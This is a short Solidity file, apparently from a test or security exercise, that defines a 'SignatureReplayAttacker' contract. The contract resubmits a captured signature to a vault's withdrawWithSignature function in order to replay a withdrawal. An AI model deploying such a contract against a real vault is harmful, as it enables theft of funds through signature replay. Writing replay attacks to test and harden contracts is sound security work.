// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.38;

interface ISignatureWithdrawal {
    function withdrawWithSignature(
        address payable recipient,
        uint256 amount,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external;
}

contract SignatureReplayAttacker {
    ISignatureWithdrawal public immutable vault;

    constructor(ISignatureWithdrawal _vault) {
        vault = _vault;
    }

    function replay(address payable recipient, uint256 amount, uint256 deadline, uint8 v, bytes32 r, bytes32 s)
        external
    {
        vault.withdrawWithSignature(recipient, amount, deadline, v, r, s);
    }
}
